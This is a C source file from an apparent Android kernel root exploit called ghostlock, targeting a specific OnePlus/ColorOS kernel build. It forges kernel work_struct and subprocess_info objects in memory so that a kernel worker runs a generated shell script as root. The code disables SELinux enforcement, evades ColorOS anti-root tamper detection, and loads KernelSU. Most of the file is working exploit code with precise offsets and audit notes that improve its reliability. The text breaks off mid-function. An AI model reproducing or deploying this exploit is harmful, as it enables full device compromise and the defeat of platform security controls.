/*
 * umh_root.c — UMH root via fake work_struct injection into system_unbound_wq
 *
 * Ported from JoinChang/ghostlock-oneplus (same kernel build
 * 6.6.89-android15-8-gf4dc45704e54-abogki446052083-4k — offsets verified
 * against our live kallsyms dump).
 *
 * The kernel's worker thread calls call_usermodehelper_exec_work() on the
 * fake work, which forks /system/bin/sh with ROOT creds (kernel-thread
 * init_cred) — no setuid/setenforce syscall ever fires, so the ColorOS
 * anti-root hook never sets the tamper tag (no watchdog reboot, no app
 * kills at startup).
 *
 * ADDRESS CLASS (PKJ110): workqueue structs live in kernel image .data —
 * MUST use configfs (pipe read of image pages panics). The fake
 * structures live on page_base (physmap slab page) — pipe is fine.
 */

#include "common.h"

#define UMH_SCRIPT_PATH "/data/local/tmp/.ghostlock_root.sh"

/* Page layout: fake subprocess_info and umh data on the reclaimed page,
 * in the gap between the fops table (0x1000+) and fake_w0 (0x2220). */
#define UMH_WORK_OFF 0x2000
#define UMH_DATA_OFF 0x2080

/* Workqueue internal struct offsets (kernel-internal, stable across 6.x) */
#define WQ_DFL_PWQ_OFF 0xb0
#define PWQ_POOL_OFF 0x00
#define PWQ_WQ_OFF 0x08
#define PWQ_WORK_COLOR_OFF 0x10
#define PWQ_REFCNT_OFF 0x18
#define PWQ_NR_IN_FLIGHT_OFF 0x1c
#define PWQ_NR_ACTIVE_OFF 0x5c
#define PWQ_MAX_ACTIVE_OFF 0x60
#define POOL_WORKLIST_OFF 0x28
#define POOL_NR_IDLE_OFF 0x3c
#define WORK_DATA_OFF 0x00
#define WORK_ENTRY_OFF 0x08
#define WORK_FUNC_OFF 0x18

/* Kernel subprocess_info layout (mirrors include/linux/umh.h) */
struct umh_subprocess_info {
  uint8_t work[48];
  uint64_t complete;
  uint64_t path;
  uint64_t argv;
  uint64_t envp;
  int32_t wait;
  int32_t retval;
  uint64_t init;
  uint64_t cleanup;
  uint64_t data;
};

struct umh_completion {
  uint32_t done;
  uint32_t pad0;
  uint32_t lock;
  uint32_t pad1;
  uint64_t next;
  uint64_t prev;
};

struct umh_kernel_data {
  struct umh_completion completion;
  char sh_path[64];
  char sh_argv0[16];
  char script_path[256];
  uint64_t argv[4];
  uint64_t envp[1];
};

/*
 * AUDIT M-19 (round 2 follow-up, 2026-12-05): these two structures MIRROR
 * kernel layouts that we do not control. If either drifts (upstream adds a
 * subprocess_info field, oplus adds an ANDROID_KABI_RESERVE slot, or someone
 * edits a member here) the fake objects silently overrun into the next object
 * on the page — in particular into the fake rt_mutex_waiter at W0_OFF, which
 * would corrupt the pselect() primitive we are already exploiting.
 *
 * The page budget is thin (see the asserts below): 16 B between the fake
 * subprocess_info and the UMH data, and only 8 B between the UMH data and
 * W0_OFF. Encode the budget so the next edit fails the BUILD instead of the
 * device.
 *
 * Layout facts verified 2026-12-06 against this kernel:
 *   - include/linux/workqueue.h: struct work_struct = atomic_long_t(8) +
 *     list_head(16) + work_func_t(8) = 32 B, plus ANDROID_KABI_RESERVE(1)(2)
 *     = 16 B because CONFIG_ANDROID_KABI_RESERVE=y → 48 B.
 *   - CONFIG_DEBUG_LOCK_ALLOC is NOT set on this build (checked
 *     /proc/config.gz), so work_struct has no lockdep_map → work[48] is exact.
 */
_Static_assert(sizeof(struct umh_subprocess_info) == 112,
               "subprocess_info mirror drifted from the kernel layout");
_Static_assert(offsetof(struct umh_subprocess_info, work) == 0,
               "subprocess_info.work must be the first member");
_Static_assert(offsetof(struct umh_subprocess_info, retval) == 84,
               "subprocess_info.retval offset drifted (read back after exec)");
_Static_assert(sizeof(struct umh_kernel_data) == 408,
               "umh_kernel_data mirror drifted from the fake page layout");
_Static_assert(offsetof(struct umh_kernel_data, completion) == 0,
               "umh_kernel_data.completion must be the first member");
/* Page budget: the fake objects must not collide with each other or with the
 * fake rt_mutex_waiter at W0_OFF. */
_Static_assert(UMH_WORK_OFF + sizeof(struct umh_subprocess_info) <=
                   UMH_DATA_OFF,
               "fake subprocess_info overruns the UMH data area");
_Static_assert(UMH_DATA_OFF + sizeof(struct umh_kernel_data) <= W0_OFF,
               "fake UMH data overruns the fake rt_mutex_waiter at W0_OFF");

/* --- Image-vs-slab address-aware helpers -------------------------------- */

static int umh_target_is_image(uintptr_t target) {
  /* kernel image (KASLR range) → configfs; physmap (0xffffff80..) → pipe */
  if (!kaslr_done) {
    return 0;
  }
  return target >= kaslr_base && target < kaslr_base + 0x3000000ULL;
}

static int umh_read_data(int fd, uintptr_t target, void *data, size_t len) {
  if (umh_target_is_image(target)) {
    return kernel_read_data(fd, target, data, len) == (ssize_t)len;
  }
  if (pipe_phys_read_data(fd, target, data, len)) {
    return 1;
  }
  return kernel_read_data(fd, target, data, len) == (ssize_t)len;
}

static int umh_write_data(int fd, uintptr_t target, const void *data,
                          size_t len) {
  if (umh_target_is_image(target)) {
    return kernel_write_data(fd, target, data, len) == (ssize_t)len;
  }
  if (pipe_phys_write_data(fd, target, data, len)) {
    return 1;
  }
  return kernel_write_data(fd, target, data, len) == (ssize_t)len;
}

static uint64_t umh_read64(int fd, uintptr_t target) {
  uint64_t value = 0;
  umh_read_data(fd, target, &value, sizeof(value));
  return value;
}

static uint32_t umh_read32(int fd, uintptr_t target) {
  return (uint32_t)umh_read64(fd, target);
}

static int umh_write64(int fd, uintptr_t target, uint64_t value) {
  return umh_write_data(fd, target, &value, sizeof(value));
}

static int umh_write32(int fd, uintptr_t target, uint32_t value) {
  return umh_write_data(fd, target, &value, sizeof(value));
}

/* --- Wake idle workers via PTY alloc/dealloc (ghostlock parity) --------- */

static int wake_system_unbound(void) {
  char slave_name[128];
  int master_fd = posix_openpt(O_RDWR | O_NOCTTY | O_CLOEXEC);
  if (master_fd < 0 || grantpt(master_fd) != 0 || unlockpt(master_fd) != 0 ||
      ptsname_r(master_fd, slave_name, sizeof(slave_name)) != 0) {
    if (master_fd >= 0) {
      close(master_fd);
    }
    return 0;
  }
  int slave_fd = open(slave_name, O_RDWR | O_NOCTTY | O_CLOEXEC);
  if (slave_fd < 0) {
    close(master_fd);
    return 0;
  }
  int master_ok = close(master_fd) == 0;
  int slave_ok = close(slave_fd) == 0;
  return master_ok && slave_ok;
}

/* --- Root script (runs as the UMH-spawned root sh) ---------------------- */

/*
 * Create a fresh 0755 script at `path` without following symlinks and
 * without ever truncating a file that someone else may have re-created
 * between our unlink and open (AUDIT H-6, 2026-12-05).
 *
 * /data/local/tmp is shell:shell 0771, so any shell-uid process can plant a
 * symlink or replace the file: a root-executed script there is a root-code-
 * execution primitive for anyone at that uid. We cannot make the directory
 * private, so we minimise the window and refuse to follow links.
 *
 * Returns the fd or -1.
 */
static int create_script_exclusive(const char *path) {
  unlink(path); /* drop any planted link/file first */
  int fd = open(path, O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW | O_CLOEXEC,
                0700);
  if (fd < 0) {
    pr_warning("umh: cannot create %s errno=%d (refusing symlink)\n", path,
               errno);
    return -1;
  }
  return fd;
}

/*
 * AUDIT H-0 (round 2, 2026-12-05): the generated script used to do
 *   SEL_ORIG=$(cat /sys/fs/selinux/enforce)
 * to "remember" the original value. That is wrong: install_umh_root() writes
 * enforcing=0 BEFORE it wakes the worker, so by the time the script runs the
 * file already reads 0 — the script "restores" 0 and leaves the device
 * permissive. And on the UMH success path the script is the ONLY restorer
 * (install_child_root returns 1, so root.c's verified restore never runs).
 *
 * Fix: the parent knows the true original (read at line ~499) and injects it
 * as a literal. `sel_orig` is 0/1/0xff; for 0xff we emit an empty value so the
 * script leaves the flag alone rather than guessing.
 */
static int write_root_script(uint8_t sel_orig) {
  int sfd = create_script_exclusive(UMH_SCRIPT_PATH);
  if (sfd < 0) {
    /* AUDIT H-0b: caller must NOT inject a work item pointing at a script we
     * failed to create (a shell-uid process can win the unlink/open race with
     * a regular file, and the kernel would then run THAT file as root). */
    return 0;
  }
  char sel_literal[8];
  if (sel_orig == 0 || sel_orig == 1) {
    snprintf(sel_literal, sizeof(sel_literal), "%u", (unsigned)sel_orig);
  } else {
    sel_literal[0] = '\0';
  }
  char sel_line[64];
  snprintf(sel_line, sizeof(sel_line), "SEL_ORIG=%s\n", sel_literal);
  const char *script =
      "#!/system/bin/sh\n"
      /* AUDIT H-2 remain (round 3, 2026-12-06): this script is created 0700-
       * 0755 in a shell:shell 0771 directory and executed as ROOT. Leaving it
       * behind after the run both (a) leaves a root-executable file that any
       * shell-uid process can race/replace and (b) is a ColorOS tamper
       * artifact. Remove ourselves on exit. `$0` is the script path because the
       * kernel runs argv = {"sh", <script_path>}. SIGKILL cannot be trapped,
       * so this is best-effort; start.sh's GHOSTLOCK_CLEAN also removes it. */
      "trap 'rm -f -- \"$0\"' EXIT\n"
      /*
       * AUDIT A-15 (round 25, 2026-12-12): restore SELinux from a SIGNAL trap
       * as well as on the normal path.
       *
       * The parent (install_umh_root) writes permissive before releasing this
       * child, and on the primary UMH path nothing else restores it: the other
       * restorer, root.c's install_android_root(), belongs to the fallback path
       * and does not run when UMH succeeds.
       *
       * The normal-path restore sits after the Swordfish loop below, which can
       * run for up to 15 x 2 s = 30 s, and this shell is SIGKILLed shortly
       * after it launches ksud. SIGKILL cannot be trapped — but the launcher
       * (tools/start.sh) sends SIGTERM first and Ctrl-C sends SIGINT, so
       * trapping those recovers the enforce value in the common cases instead
       * of leaving the device permissive indefinitely.
       *
       * The restored value is the one OBSERVED at start (AUDIT H-5): never
       * force enforcing=1, because a prior failed run may have left the device
       * permissive deliberately and forcing 1 would break root.c's "keep
       * permissive until the framework restarts" contract on a soft reboot.
       *
       * $SEL_ORIG is spliced in by the parent right after the shebang, so it is
       * assigned before this handler can ever run.
       */
      "restore_selinux() {\n"
      "  if [ \"$SEL_ORIG\" = 0 ] || [ \"$SEL_ORIG\" = 1 ]; then\n"
      "    echo \"$SEL_ORIG\" > /sys/fs/selinux/enforce 2>/dev/null\n"
      "    echo \"script selinux-restored value=$SEL_ORIG "
      "enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null) ts=$(date +%s)\" "
      ">> \"$SF\" 2>/dev/null\n"
      "  fi\n"
      "}\n"
      "trap 'restore_selinux; rm -f -- \"$0\"; exit 143' TERM INT HUP\n"
      /* AUDIT M-20 (round 2): the UMH child is started with an EMPTY
       * environment, so PATH may be unset and every bare command name below
       * would fail (silently — this script's stdout goes nowhere). Set it. */
      "PATH=/system/bin:/system/xbin:/vendor/bin:/product/bin\n"
      "export PATH\n"
      /* AUDIT H-2 remain (round 3, 2026-12-06): write the FIRST status line
       * immediately — before pm/find/ksud, any of which can block for a long
       * time (or forever) in this kernel-spawned context. Previously the first
       * write happened after the whole KSU-loading preamble, so "no script
       * lines in the status file" could not distinguish "UMH never executed
       * the script" from "it died/hung in the preamble". With this line the
       * file tells us which. Also proves the write path (uid 0 ->
       * shell_data_file, permissive) works before we rely on it later. */
      "SF=/data/local/tmp/ghostlock_swordfish.txt\n"
      "echo \"script enter pid=$$ uid=$(id -u) ctx=$(id -Z 2>/dev/null) "
      "ts=$(date +%s)\" >> \"$SF\" 2>/dev/null\n"
      "echo '[+] root shell pid='$$ 'uid='$(id -u)\n"
      /* Locate the manager's libksud.so.
       *
       * `find /data/app -path ...` does NOT work from this context: the UMH
       * child cannot enumerate /data/app, so find silently returns nothing
       * (verified 2026-12-05: find gave 0 results while the exact path was
       * readable). Derive the path from `pm path <pkg>` instead -- that works
       * and keeps the version in lockstep with the installed manager. Keep
       * the old `find` as a last-ditch fallback, then the on-disk ksud. */
      "KSUD=\n"
      "APK=$(pm path me.weishu.kernelsu 2>/dev/null | head -1)\n"
      "APK=${APK#package:}\n"
      "if [ -n \"$APK\" ]; then\n"
      "  ADIR=$(dirname \"$APK\")\n"
      "  if [ -x \"$ADIR/lib/arm64/libksud.so\" ]; then\n"
      "    KSUD=$ADIR/lib/arm64/libksud.so\n"
      "  elif [ -f \"$ADIR/lib/arm64/libksud.so\" ]; then\n"
      "    KSUD=$ADIR/lib/arm64/libksud.so\n"
      "  fi\n"
      "fi\n"
      "if [ -z \"$KSUD\" ]; then\n"
      "  KSUD=$(find /data/app -path '*/me.weishu.kernelsu*/lib/arm64/"
      "libksud.so' 2>/dev/null | head -1)\n"
      "fi\n"
      "if [ -z \"$KSUD\" ]; then KSUD=/data/adb/ksu/bin/ksud; fi\n"
      /* AUDIT H-2b (round 3, 2026-12-06): phase markers. Observed on device:
       * the script writes "script enter" and then NOTHING, yet KSU does get
       * loaded — so it runs but dies/blocks somewhere in the preamble, which
       * no log could show (kernel UMH stdout goes nowhere). These markers are
       * the only way to localise it. Cheap: one append each. */
      "echo \"script phase=ksud_resolved ksud=[$KSUD] ts=$(date +%s)\" "
      ">>\"$SF\" 2>/dev/null\n"
      "echo '[*] ksud candidate:' $KSUD\n"
      /* AUDIT H-0 (round 2): SEL_ORIG is injected by the parent below, not
       * read here — by the time this script runs the file already says 0. */
      "echo '[*] selinux before=' \"$SEL_ORIG\"\n"
      /* Independent of PATH: the UMH child has an EMPTY environment, so
       * `seq` may not resolve. Use the shell's own counter arithmetic. */
      "wait_ksu() {\n"
      "  _i=0\n"
      "  while [ \"$_i\" -lt 30 ]; do\n"
      "    grep -q kernelsu /proc/modules 2>/dev/null && return 0\n"
      "    _i=$((_i + 1))\n"
      "    sleep 1\n"
      "  done\n"
      "  return 1\n"
      "}\n"
      "if grep -q kernelsu /proc/modules 2>/dev/null; then\n"
      "  echo '[+] KernelSU already loaded'\n"
      "elif [ -x \"$KSUD\" ] || [ -f \"$KSUD\" ]; then\n"
      "  echo '[*] ksud:' $KSUD\n"
      "  chmod 755 \"$KSUD\" 2>/dev/null\n"
      "  mkdir -p /data/adb/ksu 2>/dev/null\n"
      "  echo '[*] ksud late-load'\n"
      "  setsid \"$KSUD\" late-load --package-name me.weishu.kernelsu "
      "--allow-shell </dev/null >/dev/null 2>&1 &\n"
      "  if wait_ksu; then\n"
      "    echo '[+] KSU LOADED'\n"
      "    KSU_OK=1\n"
      "  else\n"
      "    echo '[!] KSU NOT loaded'\n"
      "    KSU_OK=0\n"
      "  fi\n"
      "else\n"
      "  echo '[!] no ksud candidate; KSU not loaded'\n"
      "  KSU_OK=0\n"
      "fi\n"
      /* --- Swordfish (ColorOS launch-time AOT) mitigation -----------------
       * Root cause of the "all apps crash at launch" regression observed on
       * zeroing boots (run168/169/172/173): ColorOS 'Swordfish' performs
       * launch-time dex2oat INSIDE the app's :background process, passing
       * the OAT output via an inherited --oat-fd. With the secureguard
       * hooks neutralized, that fd path breaks and dex2oat dies with
       * "Output must be supplied with either --oat-file or --oat-fd"
       * (observed in logcat), leaving the app's dex uncompiled -> class
       * loading fails -> NPE cascade (ClientTransactionListenerController
       * context null / Instrumentation null). Empirically (run174 boot):
       * setprop persist.sys.swordfish.launchapp.enable 0 made settings
       * launch cleanly again while root stayed intact.
       *
       * Disable BOTH the launch and install Swordfish AOT paths so ART
       * falls back to the standard verify/JIT flow, which does not depend
       * on the broken fd handoff. The props are read by dex2oat at exec
       * time, so they take effect immediately for future launches.
       * persist.* survives reboots (escape hatch: setprop ... 1). */
      "echo '[*] swordfish: disabling launch/install AOT (fd path broken "
      "after hook zeroing)'\n"
      "echo \"script phase=ksu_done ksu_ok=${KSU_OK:-0} ts=$(date +%s)\" "
      ">>\"$SF\" 2>/dev/null\n"
      /* run175/176/177 lesson: the UMH-spawned sh (kernel sid) could not
       * reliably land the props at 0, and its stdout goes nowhere (kernel
       * UMH child has no terminal) — so every attempt below now (a) keeps
       * its stderr, (b) appends results to the on-disk status file, and
       * (c) re-verifies with getprop before declaring anything. The
       * detached shell-context watcher forked by fork_swordfish_watcher()
       * is the PRIMARY path (it uses the exact su -c command proven to
       * work manually); this script section is defense-in-depth. */
      "setprop persist.sys.swordfish.launchapp.enable 0 2>>\"$SF\"\n"
      "echo \"script direct-setprop rc=$?\" >> \"$SF\"\n"
      "SF_OK=0\n"
      "SF_I=0\n"
      "while [ \"$SF_I\" -lt 15 ]; do\n"
      "  SF_I=$((SF_I + 1))\n"
      "  LA=$(getprop persist.sys.swordfish.launchapp.enable)\n"
      "  IN=$(getprop persist.sys.swordfish.installapp.enable)\n"
      "  [ \"$LA\" = 0 ] && [ \"$IN\" = 0 ] && SF_OK=1 && break\n"
      "  if [ -x /system/bin/su ]; then\n"
      "    /system/bin/su -c 'setprop persist.sys.swordfish.launchapp.enable "
      "0; setprop persist.sys.swordfish.installapp.enable 0' >>\"$SF\" 2>&1\n"
      "  fi\n"
      "  if [ -x /data/adb/ksu/bin/resetprop ]; then\n"
      "    /system/bin/su -c 'resetprop persist.sys.swordfish.launchapp."
      "enable 0; resetprop persist.sys.swordfish.installapp.enable 0' "
      ">>\"$SF\" 2>&1\n"
      "  fi\n"
      "  sleep 2\n"
      "done\n"
      "LA=$(getprop persist.sys.swordfish.launchapp.enable)\n"
      "IN=$(getprop persist.sys.swordfish.installapp.enable)\n"
      "if [ \"$LA\" = 0 ] && [ \"$IN\" = 0 ]; then SF_OK=1; fi\n"
      "echo \"script sf-done ok=$SF_OK launch=[$LA] install=[$IN] ts=$(date "
      "+%s)\" >> \"$SF\"\n"
      /* AUDIT A-15: reuse the same helper the signal trap uses, so the normal
       * path and the interrupted path cannot drift apart. */
      "restore_selinux\n"
      "echo \"[*] enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null) "
      "ksu_ok=${KSU_OK:-0}\"\n"
      /* Machine-readable verdict for the operator (the UMH child's stdout
       * goes nowhere, so the on-disk status file is the only channel). */
      "echo \"script RESULT ksu=${KSU_OK:-0} sf=$SF_OK "
      "enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null) ts=$(date +%s)\" "
      ">> \"$SF\"\n"
      "echo '[*]' $(id)\n"
      "echo '[+] done'\n";
  /*
   * AUDIT H-0 (round 2): splice the parent-supplied SEL_ORIG in right after
   * the shebang. Doing it at runtime keeps the big literal readable, and the
   * value is a single digit we format ourselves (no injection surface).
   */
  char full[8192];
  const char *shebang = "#!/system/bin/sh\n";
  size_t shebang_len = strlen(shebang);
  if (strncmp(script, shebang, shebang_len) == 0) {
    int n = snprintf(full, sizeof(full), "%.*s%s%s", (int)shebang_len, script,
                     sel_line, script + shebang_len);
    if (n < 0 || (size_t)n >= sizeof(full)) {
      pr_warning("umh: root script too large for buffer (%d/%zu)\n", n,
                 sizeof(full));
      fsync(STDERR_FILENO);
      close(sfd);
      unlink(UMH_SCRIPT_PATH);
      return 0;
    }
  } else {
    int n = snprintf(full, sizeof(full), "%s%s", sel_line, script);
    if (n < 0 || (size_t)n >= sizeof(full)) {
      pr_warning("umh: root script too large for buffer (%d/%zu)\n", n,
                 sizeof(full));
      fsync(STDERR_FILENO);
      close(sfd);
      unlink(UMH_SCRIPT_PATH);
      return 0;
    }
  }
  /*
   * AUDIT H-0c (round 2, 2026-12-05): a short write used to be a warning only,
   * so a truncated script was still chmod 0755 and still got exec'd as root by
   * the kernel. Loop until everything is written, and treat failure as fatal
   * for this stage (unlink + refuse to inject).
   */
  size_t slen = strlen(full);
  size_t written = 0;
  while (written < slen) {
    ssize_t w = write(sfd, full + written, slen - written);
    if (w < 0) {
      if (errno == EINTR) {
        continue;
      }
      pr_warning("umh: write root script errno=%d — refusing to inject\n",
                 errno);
      fsync(STDERR_FILENO);
      close(sfd);
      unlink(UMH_SCRIPT_PATH);
      return 0;
    }
    if (w == 0) {
      break;
    }
    written += (size_t)w;
  }
  if (written != slen) {
    pr_warning("umh: short write of root script (%zu/%zu) — refusing to "
               "inject a truncated script\n", written, slen);
    fsync(STDERR_FILENO);
    close(sfd);
    unlink(UMH_SCRIPT_PATH);
    return 0;
  }
  if (fchmod(sfd, 0755) != 0) {
    pr_warning("umh: chmod root script errno=%d\n", errno);
  }
  close(sfd);
  return 1;
}

/* --- Swordfish auto-disable watcher (run175/176/177 lesson) -------------
 *
 * The UMH root script's setprop attempts run with the kernel sid; they were
 * never observable (kernel UMH children have no stdout) and never reliably
 * landed the props at 0. The ONLY path proven live is the manual one:
 * shell-domain process → /system/bin/su (u:r:ksu:s0) → setprop.
 *
 * DESIGN (fork-safety, audited 2026-08-18): the exploit process is
 * multi-threaded (waiter/owner/consumer pthreads are never joined), so a
 * fork() child must not call non-async-signal-safe functions (system(),
 * popen(), vsnprintf()) — libc locks held by sibling threads would be dead.
 * Therefore the child ONLY does open/dup2/close/setsid/execve/_exit and
 * exec's the shell script below; all retry/verify/log logic lives in the
 * script. The status file is TRUNCATED (O_TRUNC keeps the inode) by
 * ghostlock_sf_status_reset() BEFORE the UMH root script is queued — never
 * unlink()d — so the UMH script's already-open ">>" fd keeps pointing at the
 * same file and its verdict lines are not orphaned.
 *
 * Operator gate: the ordered app validation may only start after the status
 * file shows "watcher RESULT=OK". GHOSTLOCK_NO_SWORDFISH=1 skips. */

#define SWORDFISH_STATUS "/data/local/tmp/ghostlock_swordfish.txt"
#define SF_WATCH_SCRIPT "/data/local/tmp/.ghostlock_sf_watch.sh"

extern char **environ;

/*
 * AUDIT H-2 remain (round 3, 2026-12-06): truncate the shared status file
 * exactly ONCE per run, BEFORE the UMH root script is queued.
 *
 * Why it must be this early: the root script appends its own verdict lines
 * ("script pid=...", "script sf-done ...", "script RESULT ...") to the same
 * file. Resetting later — which is what fork_swordfish_watcher() used to do,
 * right after install_umh_root() returned success — wiped those lines,
 * because UMH_NO_WAIT only waits for kernel_execve() and the script was still
 * running. Diagnosing the swordfish path from that file was therefore
 * impossible; every run in ghostlock-run.log had zero "script RESULT" lines.
 *
 * O_TRUNC (not unlink) is deliberate: it keeps the inode, so a writer that
 * already has the file open keeps appending to the same file.
 *
 * Returns 1 when the file is fresh/absent afterwards, 0 when it could not be
 * opened (the run still proceeds — this is a diagnostic channel, not a
 * correctness gate).
 */
static int ghostlock_sf_status_reset(void) {
  int fd =
      open(SWORDFISH_STATUS, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
  if (fd < 0) {
    pr_warning("umh: cannot reset status file %s errno=%d (diagnostics may be "
               "stale)\n", SWORDFISH_STATUS, errno);
    fsync(STDERR_FILENO);
    return 0;
  }
  close(fd);
  return 1;
}

/*
 * AUDIT A-16 (round 25, 2026-12-12): does the status file contain `needle`?
 *
 * The UMH child's stdout goes nowhere, so the on-disk status file is the ONLY
 * channel the root script has for reporting what actually happened ("script
 * enter ...", "script RESULT ksu=... sf=..."). Before this helper nothing in
 * the exploit ever read it back, which is why a successful execve with a dead
 * script was indistinguishable from real success.
 *
 * Bounded read: the file only ever holds a few dozen short lines, and we cap at
 * 8 KiB so a hostile/runaway writer in the world-writable directory cannot make
 * us allocate without limit. Returns 1 if found, 0 otherwise (including on any
 * open/read error — absence of evidence must not be reported as evidence).
 */
static int umh_status_file_has(const char *needle) {
  if (!needle || !needle[0]) {
    return 0;
  }
  int fd = open(SWORDFISH_STATUS, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return 0;
  }
  char buf[8193];
  size_t len = 0;
  while (len < sizeof(buf) - 1) {
    ssize_t n = read(fd, buf + len, sizeof(buf) - 1 - len);
    if (n <= 0) {
      break;
    }
    len += (size_t)n;
  }
  close(fd);
  buf[len] = '\0';
  return strstr(buf, needle) != NULL;
}

static void write_sf_watch_script(void) {
  /*
   * AUDIT H-6 (2026-12-05): same symlink/planting concern as the root
   * script — this one is exec'd as `sh <path>` too. Create exclusively.
   */
  int sfd = create_script_exclusive(SF_WATCH_SCRIPT);
  if (sfd < 0) {
    return;
  }
  const char *script =
      "#!/system/bin/sh\n"
      "# GhostLock Swordfish watcher - exec'd detached by the exploit.\n"
      "# Retries the shell->su setprop path (the only one proven live)\n"
      "# until BOTH props verify 0 via getprop, then writes the verdict.\n"
      /* AUDIT H-2 remain (round 3, 2026-12-06): remove our own script on exit.
       * This one runs as the shell uid, not root, so it is a weaker surface
       * than the root script — but it is exec'd from a world-writable
       * directory and is a leftover artifact either way. Best-effort (a
       * SIGKILL skips the trap); the status file is deliberately KEPT because
       * it is the operator gate. */
      "trap 'rm -f -- \"$0\"' EXIT\n"
      "SF=/data/local/tmp/ghostlock_swordfish.txt\n"
      "echo \"watcher pid=$$ start=$(date +%s) uid=$(id -u)\" >> \"$SF\"\n"
      "ok=0\n"
      "w=0\n"
      "while [ \"$w\" -lt 45 ]; do\n"
      "  w=$((w+1))\n"
      "  if [ -x /system/bin/su ]; then\n"
      "    /system/bin/su -c 'setprop persist.sys.swordfish.launchapp.enable "
      "0; setprop persist.sys.swordfish.installapp.enable 0' >/dev/null 2>&1\n"
      "    /system/bin/su -c 'resetprop persist.sys.swordfish.launchapp."
      "enable 0; resetprop persist.sys.swordfish.installapp.enable 0' "
      ">/dev/null 2>&1\n"
      "  else\n"
      "    setprop persist.sys.swordfish.launchapp.enable 0 >/dev/null 2>&1\n"
      "    setprop persist.sys.swordfish.installapp.enable 0 >/dev/null 2>&1\n"
      "  fi\n"
      "  LA=$(getprop persist.sys.swordfish.launchapp.enable)\n"
      "  IN=$(getprop persist.sys.swordfish.installapp.enable)\n"
      "  if [ \"$LA\" = \"0\" ] && [ \"$IN\" = \"0\" ]; then ok=1; break; fi\n"
      "  if [ \"$w\" = \"1\" ] || [ $((w % 5)) = \"0\" ]; then\n"
      "    echo \"watcher attempt=$w launch=[$LA] install=[$IN]\" >> \"$SF\"\n"
      "  fi\n"
      "  sleep 3\n"
      "done\n"
      "LA=$(getprop persist.sys.swordfish.launchapp.enable)\n"
      "IN=$(getprop persist.sys.swordfish.installapp.enable)\n"
      "if [ \"$LA\" = \"0\" ] && [ \"$IN\" = \"0\" ]; then ok=1; fi\n"
      "if [ \"$ok\" = \"1\" ]; then\n"
      "  echo \"watcher RESULT=OK attempt=$w launch=[$LA] install=[$IN] "
      "end=$(date +%s)\" >> \"$SF\"\n"
      "else\n"
      "  echo \"watcher RESULT=FAIL attempts=$w launch=[$LA] install=[$IN] "
      "end=$(date +%s)\" >> \"$SF\"\n"
      "fi\n";
  size_t slen = strlen(script);
  ssize_t wr = write(sfd, script, slen);
  if (wr != (ssize_t)slen) {
    pr_warning("umh: short write of watcher script (%zd/%zu) errno=%d\n", wr,
               slen, errno);
  }
  if (fchmod(sfd, 0755) != 0) {
    pr_warning("umh: chmod watcher script errno=%d\n", errno);
  }
  close(sfd);
}

void fork_swordfish_watcher(void) {
  char *nosf = getenv("GHOSTLOCK_NO_SWORDFISH");
  if (nosf && nosf[0] == '1') {
    pr_success("【Swordfish看守器】已禁用\n");
    return;
  }

  write_sf_watch_script();
  /*
   * AUDIT H-8 (2026-12-05): verify the script actually exists before
   * claiming the watcher started — exec of a missing file exits 127 and the
   * swordfish props are then never retried.
   *
   * AUDIT H-8 (round 2): but a missing WATCHER must not abort a run that has
   * already obtained root — this used to pr_error() (exit -1) AFTER
   * umh_root_done=1 and 【7/7 成功】, killing a successful run over a cosmetic
   * helper. Warn and skip.
   */
  if (access(SF_WATCH_SCRIPT, R_OK) != 0) {
    pr_warning("【Swordfish看守器】脚本不可读 %s errno=%d（watchdog 不会运行）\n",
               SF_WATCH_SCRIPT, errno);
    fsync(STDERR_FILENO);
    return;
  }

  /* AUDIT H-2 remain (round 3, 2026-12-06): the status file is NO LONGER
   * truncated here. Resetting it at this point ran AFTER install_umh_root()
   * had already queued the root script, and the script is only guaranteed to
   * have EXEC'd (UMH_NO_WAIT completes right after kernel_execve, see
   * kernel/umh.c:119-120) — it is still running and still appending its
   * "script ..." lines. This O_TRUNC therefore erased the UMH script's own
   * verdict: no run in the log ever contained a "script RESULT" line.
   *
   * The reset now happens in ghostlock_sf_status_reset(), called by
   * install_umh_root() BEFORE the work item is queued. Kept here for nothing
   * more than the start marker append (the file is already fresh). */
  const char *start = "watcher spawn pending (fork next)\n";
  int sfd = open(SWORDFISH_STATUS, O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC,
                 0644);
  if (sfd >= 0) {
    (void)write(sfd, start, strlen(start));
    close(sfd);
  }

  /* argv/envp prepared in the parent (inherited across fork). */
  char *argv[] = {(char *)"sh", (char *)SF_WATCH_SCRIPT, NULL};

  pid_t pid = fork();
  if (pid < 0) {
    /*
     * AUDIT N-2 (round 3, 2026-12-06): pr_error() here (exit -1) killed a run
     * that had ALREADY succeeded — the caller sets umh_root_done=1 and prints
     * 【7/7 获取ROOT】成功 BEFORE calling us, so exiting discards a working root
     * and makes start.sh report failure. Same class as the H-8 fix (a missing
     * cosmetic helper must never abort a successful exploit); warn and skip.
     */
    pr_warning("【Swordfish看守器】fork 失败 errno=%d（props 不会被自动关闭，"
               "但 root 已取得）\n", errno);
    fsync(STDERR_FILENO);
    return;
  }
  if (pid == 0) {
    /* Child: async-signal-safe calls ONLY, then exec the watcher script.
     * Detach from the exploited process's session so `timeout 115` and the
     * exploit's own exit cannot kill the watcher. */
    setsid();
    int nfd = open("/dev/null", O_RDWR);
    if (nfd >= 0) {
      dup2(nfd, STDIN_FILENO);
      dup2(nfd, STDOUT_FILENO);
      dup2(nfd, STDERR_FILENO);
      if (nfd > STDERR_FILENO) {
        close(nfd);
      }
    }
    execve("/system/bin/sh", argv, environ);
    _exit(127); /* exec failed */
  }

  pr_success("【Swordfish看守器】已启动\n");
  fsync(STDERR_FILENO);
}

/* --- Main UMH root function --------------------------------------------- */

int install_umh_root(int configfs_fd) {
  int fd = configfs_fd;
  uintptr_t wq_image = 0;

  /*
   * AUDIT P-1 (round 4, 2026-12-12): every early failure below now jumps to
   * fail_unlink, whose body reads ALL of the state variables declared further
   * down. They are therefore declared and zero-initialised HERE, at the top,
   * so that jumping over their "initialisation" cannot leave them
   * indeterminate.
   *
   * The `linked` / `selinux_dropped` guards make those reads unreachable on
   * the early paths anyway (both are still 0), but relying on that would be
   * exactly the kind of "the source looks right" reasoning this project has
